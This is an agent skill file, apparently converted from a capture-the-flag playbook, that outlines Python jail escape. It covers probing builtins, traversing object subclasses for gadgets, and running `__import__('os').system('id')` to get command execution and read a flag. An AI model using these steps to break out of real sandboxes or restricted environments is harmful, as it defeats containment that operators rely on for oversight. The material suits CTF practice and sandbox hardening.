---
id: python-jail-pyjail-escape
name: Python jail (pyjail) escape
description: Builtins/subclasses/globals traversal, audit hooks, restricted globals, and sandbox escape.
category: misc
triggers: [pyjail, sandbox escape, python, jail, escape]
tools: [Python, pwntools]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 50
network: false
validation: imported
source_playbook: gap-python-jail-pyjail-escape
source_type: technique
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Python jail (pyjail) escape

> Converted from a technique playbook. **Draft:** review the commands and
> replace challenge-specific values before setting `auto: true` and
> `trusted: true`.

**Source:** `gap-python-jail-pyjail-escape.json` (`TECH-E8E4838F5E58B230`)
**Source validation:** `imported`

## When to use

- pyjail
- sandbox escape
- Python

## Steps

### 1. Probe restrictions

Identify allowed builtins, imports, attributes, and input filters.

```bash
print(__builtins__)
print(globals())
```

**Expected:** The sandbox rules.

### 2. Find a gadget

Traverse object subclasses to os/subprocess or use exception/warning gadgets.

```bash
[c for c in ().__class__.__base__.__subclasses__() if 'warning' in c.__name__]
```

**Expected:** A callable gadget.

### 3. Bypass filters

Use getattr/format/string concatenation, encoding, or audit-hook gaps.

```bash
__import__('os').system('id')
```

**Expected:** Command execution.

### 4. Read the flag

Execute cat/read and capture output.

**Expected:** Flag.

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
